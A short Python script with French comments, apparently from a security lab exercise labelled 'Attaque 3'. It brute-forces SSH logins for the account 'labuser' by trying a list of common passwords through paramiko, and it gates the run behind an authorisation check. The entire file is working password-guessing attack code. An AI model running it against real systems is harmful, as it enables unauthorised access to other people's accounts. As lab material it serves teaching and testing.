"""Attaque 3 — Force brute SSH sur le compte 'labuser' (version laboratoire)."""
import paramiko
from config import TARGET, SSH_PORT, assert_authorized


def tente_connexion(target, user, pwd):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(target, port=SSH_PORT, username=user, password=pwd,
                       timeout=3, allow_agent=False, look_for_keys=False)
        return True
    except paramiko.AuthenticationException:
        return False
    finally:
        client.close()


def brute_ssh(target, user="labuser", passwords=None):
    assert_authorized(target)
    if passwords is None:
        passwords = ["admin", "123456", "root", "toor", "letmein", "qwerty", "Password123"]
    print(f"[brute] Cible {user}@{target}:{SSH_PORT} — {len(passwords)} essais...")
    for pwd in passwords:
        print(f"  essai : {pwd}")
        if tente_connexion(target, user, pwd):
            print(f"[brute] SUCCES — mot de passe trouve : '{pwd}'")
            return pwd
    print("[brute] Echec.")
    return None


if __name__ == "__main__":
    brute_ssh(TARGET)
